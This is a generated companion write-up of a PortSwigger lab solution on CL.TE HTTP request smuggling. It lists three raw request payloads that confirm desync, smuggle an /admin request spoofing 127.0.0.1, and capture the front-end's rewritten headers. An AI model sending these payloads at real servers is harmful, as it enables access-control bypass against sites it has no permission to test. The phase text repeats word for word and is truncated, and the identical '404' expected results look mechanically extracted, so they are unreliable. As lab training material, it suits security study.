# Exploiting HTTP request smuggling to reveal front-end request rewriting

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-132016A70A22143B`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-8/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-8/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting HTTP request smuggling to reveal front-end request rewriting! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting HTTP request smuggling to reveal front-end request rewriting! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Exploiting HTTP request smuggling to reveal front-end request rewriting and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: According to the lab's background, there is an admin panel at /admin. Let's try to access it: "Admin interface only available if logged in as an administrator, or if requested from 127.0.0.1". That being said, if the requested is from localhost, we can access to the admin panel! To bypass that, we can try to smuggle a request to /admin. But first, we need to determind the web application is vulnerable to CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding head

Documented artifact:
POST / HTTP/1.1
Host: 0ad8009603349161c0da0e7f00a2009f.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404pls HTTP/1.1
X-Foo: x

**Expected:** returns HTTP status "404 Not Found".

### exploitation: Exploitation (command 2)

Home page: According to the lab's background, there is an admin panel at /admin. Let's try to access it: "Admin interface only available if logged in as an administrator, or if requested from 127.0.0.1". That being said, if the requested is from localhost, we can access to the admin panel! To bypass that, we can try to smuggle a request to /admin. But first, we need to determind the web application is vulnerable to CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding head

Documented artifact:
POST / HTTP/1.1
Host: 0ad8009603349161c0da0e7f00a2009f.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 63
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-Forwarded-Host: 127.0.0.1
X-Foo: x

**Expected:** returns HTTP status "404 Not Found".

### exploitation: Exploitation (command 3)

Home page: According to the lab's background, there is an admin panel at /admin. Let's try to access it: "Admin interface only available if logged in as an administrator, or if requested from 127.0.0.1". That being said, if the requested is from localhost, we can access to the admin panel! To bypass that, we can try to smuggle a request to /admin. But first, we need to determind the web application is vulnerable to CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding head

Documented artifact:
POST / HTTP/1.1
Host: 0ad8009603349161c0da0e7f00a2009f.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 166
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Host: 0ad8009603349161c0da0e7f00a2009f.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 750

search=

**Expected:** returns HTTP status "404 Not Found".

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-8/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-8/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
